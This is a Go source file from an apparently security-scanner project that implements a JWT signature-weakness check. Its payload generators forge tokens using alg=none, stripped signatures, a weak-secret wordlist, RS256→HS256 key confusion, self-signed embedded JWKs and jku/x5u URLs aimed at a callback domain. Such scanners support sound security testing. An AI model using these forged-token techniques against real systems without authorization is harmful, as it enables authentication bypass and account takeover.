package activescan

import (
	"crypto"
	"crypto/hmac"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"math/big"
	"strconv"
	"strings"

	"github.com/vexar/vexar/internal/intruder"
	"github.com/vexar/vexar/internal/scanner"
)

// jwtWeakSecrets are common HMAC keys tried when the token's alg is HS*.
// A candidate is only reported when a token signed with it is *accepted*
// by the target (differential vs baseline), never on signature match alone.
var jwtWeakSecrets = []string{"secret", "key", "password", "123456", "supersecret", "jwtsecret", "letmein", "admin"}

// jwtCheck is the Phase-8 slice: alg=none acceptance, signature stripping,
// and weak HMAC secrets, all derived dynamically from the captured token
// in the Authorization header point.
var jwtCheck = Check{
	ID:        "jwt",
	Title:     "JWT signature weaknesses",
	VulnClass: "jwt-weakness",
	Severity:  scanner.High,
	Contexts:  []intruder.PayloadContext{intruder.CtxHeader},
	Locations: []string{"header"},
	Groups: []ProbeGroup{
		// Control first: if a garbage token is also "accepted", the server
		// ignores Authorization entirely and no JWT verdict is meaningful.
		{Level: 1, Role: "jwtcontrol", Dynamic: jwtControlPayloads},
		{Level: 1, Role: "jwt", Dynamic: jwtNonePayloads},
		{Level: 1, Role: "jwt", Dynamic: jwtStrippedPayload},
		{Level: 2, Role: "jwt", Dynamic: jwtWeakSecretPayloads},
		{Level: 2, Role: "jwt", Dynamic: jwtConfusionPayloads},
		{Level: 2, Role: "jwt", Dynamic: jwtSelfSignedJWKPayloads},
		// Blind by design: detection is the OAST callback when the server
		// fetches the attacker-controlled jku/x5u URL (runner blind path).
		{Level: 3, Role: "jwtblind", Dynamic: jwtJkuX5uPayloads},
	},
	Analyze: analyzeJWT,
}

func b64urlEncode(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

func b64urlDecode(s string) ([]byte, error) {
	return base64.RawURLEncoding.DecodeString(s)
}

func signHS256(headerB64, payloadB64, secret string) string {
	mac := hmac.New(sha256.New, []byte(secret))
	mac.Write([]byte(headerB64 + "." + payloadB64))
	return b64urlEncode(mac.Sum(nil))
}

// splitBearer separates an optional "Bearer " prefix from the token.
func splitBearer(v string) (prefix, token string) {
	v = strings.TrimSpace(v)
	if len(v) >= 7 && strings.EqualFold(v[:7], "bearer ") {
		return v[:7], strings.TrimSpace(v[7:])
	}
	return "", v
}

func jwtParts(token string) (hdrB64, payloadB64, sig string, ok bool) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return "", "", "", false
	}
	return parts[0], parts[1], parts[2], true
}

func jwtAlg(headerB64 string) string {
	raw, err := b64urlDecode(headerB64)
	if err != nil {
		return ""
	}
	var hdr map[string]any
	if json.Unmarshal(raw, &hdr) != nil {
		return ""
	}
	alg, _ := hdr["alg"].(string)
	return alg
}

func jwtControlPayloads(base string, _ Config) []string {
	prefix, token := splitBearer(base)
	if _, _, _, ok := jwtParts(token); !ok {
		return nil
	}
	return []string{prefix + "invalid.invalid.invalid"}
}

func jwtNonePayloads(base string, _ Config) []string {
	prefix, token := splitBearer(base)
	_, payloadB64, _, ok := jwtParts(token)
	if !ok {
		return nil
	}
	var out []string
	for _, alg := range []string{"none", "None", "NONE", "null"} {
		hdr := b64urlEncode([]byte(`{"alg":"` + alg + `","typ":"JWT"}`))
		out = append(out, prefix+hdr+"."+payloadB64+".")
	}
	return out
}

func jwtStrippedPayload(base string, _ Config) []string {
	prefix, token := splitBearer(base)
	hdrB64, payloadB64, _, ok := jwtParts(token)
	if !ok {
		return nil
	}
	return []string{prefix + hdrB64 + "." + payloadB64 + "."}
}

func jwtWeakSecretPayloads(base string, _ Config) []string {
	prefix, token := splitBearer(base)
	hdrB64, payloadB64, _, ok := jwtParts(token)
	if !ok {
		return nil
	}
	hdr := map[string]any{}
	if raw, err := b64urlDecode(hdrB64); err == nil {
		_ = json.Unmarshal(raw, &hdr)
	}
	hdr["alg"] = "HS256"
	hdr["typ"] = "JWT"
	hb, _ := json.Marshal(hdr)
	hdrB64 = b64urlEncode(hb)
	var out []string
	for _, secret := range jwtWeakSecrets {
		out = append(out, prefix+hdrB64+"."+payloadB64+"."+signHS256(hdrB64, payloadB64, secret))
	}
	return out
}

// jwtJkuX5uPayloads injects attacker-controlled key URLs into the header.
// The domain is embedded at generation time from cfg (the placeholder
// would be invisible inside the base64 header segment); detection happens
// via the blind callback if the server fetches the URL during verification.
func jwtJkuX5uPayloads(base string, cfg Config) []string {
	domain := cfg.OASTDomain
	if domain == "" {
		domain = cfg.AttackerHost
	}
	if domain == "" {
		return nil
	}
	prefix, token := splitBearer(base)
	hdrB64, payloadB64, _, ok := jwtParts(token)
	if !ok {
		return nil
	}
	hdr := map[string]any{}
	if raw, err := b64urlDecode(hdrB64); err == nil {
		_ = json.Unmarshal(raw, &hdr)
	}
	makeTok := func(mut map[string]any) string {
		hb, _ := json.Marshal(mut)
		return prefix + b64urlEncode(hb) + "." + payloadB64 + "."
	}
	withJKU := map[string]any{}
	for k, v := range hdr {
		withJKU[k] = v
	}
	withJKU["jku"] = "http://" + domain + "/jwks.json"
	withX5U := map[string]any{}
	for k, v := range hdr {
		withX5U[k] = v
	}
	withX5U["x5u"] = "http://" + domain + "/cert.pem"
	return []string{makeTok(withJKU), makeTok(withX5U)}
}

// jwtSelfSignedJWKPayloads embeds an attacker-generated RSA public key in the
// JWT "jwk" header parameter and signs the token with the matching private key.
func jwtSelfSignedJWKPayloads(base string, _ Config) []string {
	prefix, token := splitBearer(base)
	hdrB64, payloadB64, _, ok := jwtParts(token)
	if !ok {
		return nil
	}
	priv, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return nil
	}
	hdr := map[string]any{}
	if raw, err := b64urlDecode(hdrB64); err == nil {
		_ = json.Unmarshal(raw, &hdr)
	}
	hdr["alg"] = "RS256"
	hdr["typ"] = "JWT"
	hdr["jwk"] = map[string]any{
		"kty": "RSA",
		"use": "sig",
		"alg": "RS256",
		"n":   b64urlEncode(priv.PublicKey.N.Bytes()),
		"e":   b64urlEncode(big.NewInt(int64(priv.PublicKey.E)).Bytes()),
	}
	hb, err := json.Marshal(hdr)
	if err != nil {
		return nil
	}
	newHdr := b64urlEncode(hb)
	signingInput := newHdr + "." + payloadB64
	sum := sha256.Sum256([]byte(signingInput))
	sig, err := rsa.SignPKCS1v15(rand.Reader, priv, crypto.SHA256, sum[:])
	if err != nil {
		return nil
	}
	return []string{prefix + signingInput + "." + b64urlEncode(sig)}
}

func hasEmbeddedJWK(hdrB64 string) bool {
	raw, err := b64urlDecode(hdrB64)
	if err != nil {
		return false
	}
	var hdr map[string]any
	if err := json.Unmarshal(raw, &hdr); err != nil {
		return false
	}
	_, ok := hdr["jwk"]
	return ok
}

// BlindJWTHeaderKind reports "jku"/"x5u" when a blind probe payload is a
// JWT whose header carries that attacker-controlled key URL parameter.
func BlindJWTHeaderKind(payload string) string {
	fields := strings.Fields(payload)
	if len(fields) == 0 {
		return ""
	}
	token := fields[0]
	if len(fields) > 1 && strings.EqualFold(fields[0], "Bearer") {
		token = fields[1]
	}
	hdrB64, _, _, ok := jwtParts(token)
	if !ok {
		return ""
	}
	raw, err := b64urlDecode(hdrB64)
	if err != nil {
		return ""
	}
	var hdr map[string]any
	if json.Unmarshal(raw, &hdr) != nil {
		return ""
	}
	if _, has := hdr["jku"]; has {
		return "jku"
	}
	if _, has := hdr["x5u"]; has {
		return "x5u"
	}
	return ""
}

var jwtRejectMarkers = []string{"invalid signature", "signature verification failed", "signature is invalid", "malformed token", "token is expired", "invalid token"}

func jwtAccepted(base, r *ProbeResult) bool {
	if r == nil || r.Err != "" || r.Flow == nil {
		return false
	}
	body := strings.ToLower(bodyOf(r))
	for _, m := range jwtRejectMarkers {
		if strings.Contains(body, m) {
			return false
		}
	}
	if similarMasked(base, r, base) {
		return true
	}
	// Baseline was rejected; this probe was accepted.
	if statusOf(base) >= 400 && statusOf(r) >= 200 && statusOf(r) < 400 {
		return true
	}
	return false
}

func analyzeJWT(base *ProbeResult, defs []ProbeGroup, cfg Config, groups [][]*ProbeResult, pt InsertionPoint) *Analysis {
	// Only the Authorization header carries the credential being tested;
	// token-shaped values in other headers are not JWT verdicts.
	if !strings.EqualFold(pt.Name, "Authorization") {
		return nil
	}
	if base == nil || base.Flow == nil {
		return nil
	}
	// Control gate: garbage token accepted => auth header ignored.
	for g, grp := range defs {
		if grp.Role != "jwtcontrol" || g >= len(groups) {
			continue
		}
		for _, r := range groups[g] {
			if jwtAccepted(base, r) {
				return nil
			}
		}
	}
	for g, grp := range defs {
		if grp.Role != "jwt" || g >= len(groups) {
			continue
		}
		for i, r := range groups[g] {
			if r == nil || !jwtAccepted(base, r) {
				continue
			}
			_, token := splitBearer(r.Payload)
			hdrB64, payloadB64, sig, ok := jwtParts(token)
			if !ok {
				continue
			}
			alg := jwtAlg(hdrB64)
			low := strings.ToLower(alg)
			switch {
			case low == "none" || low == "null" || alg == "":
				return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
					Detail: "JWT none-algorithm accepted at " + pt.Location + " '" + pt.Name + "': probe with alg=" + strconv.Quote(alg) + " and empty signature was accepted (baseline token required a signature)."}
			case sig == "":
				return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
					Detail: "JWT signature not verified at " + pt.Location + " '" + pt.Name + "': token with stripped signature (alg=" + strconv.Quote(alg) + ") was accepted."}
			default:
				if hasEmbeddedJWK(hdrB64) {
					return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
						Detail: "JWT self-signed JWK header supported at " + pt.Location + " '" + pt.Name + "': token signed with an attacker-supplied embedded jwk header (alg=" + strconv.Quote(alg) + ") was accepted."}
				}
				// RS256→HS256 confusion: signature verifies with a
				// configured public key (PEM or DER bytes) as HMAC secret.
				for _, cand := range confusionSignatures(hdrB64, payloadB64, cfg.JWTPublicKeys) {
					if cand == sig {
						return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
							Detail: "JWT RS256→HS256 confusion accepted at " + pt.Location + " '" + pt.Name + "': token re-signed with the RSA public key as HMAC secret (alg=" + strconv.Quote(alg) + ") was accepted."}
					}
				}
				// Weak-secret match: recompute candidates and compare.
				for _, secret := range jwtWeakSecrets {
					if signHS256(hdrB64, payloadB64, secret) == sig {
						return &Analysis{Found: true, Confidence: "certain", Evidence: flatIndex(groups, g, i),
							Detail: "JWT weak HMAC secret at " + pt.Location + " '" + pt.Name + "': token re-signed with weak secret " + strconv.Quote(secret) + " (alg=" + strconv.Quote(alg) + ") was accepted."}
					}
				}
				// Accepted for an unknown reason (e.g. server ignores the
				// Authorization header entirely): tentative at best.
				return &Analysis{Found: true, Confidence: "tentative", Evidence: flatIndex(groups, g, i),
					Detail: "JWT mutation accepted at " + pt.Location + " '" + pt.Name + "': probe with alg=" + strconv.Quote(alg) + " was accepted without a verifiable signature match (server may ignore the header)."}
			}
		}
	}
	return nil
}
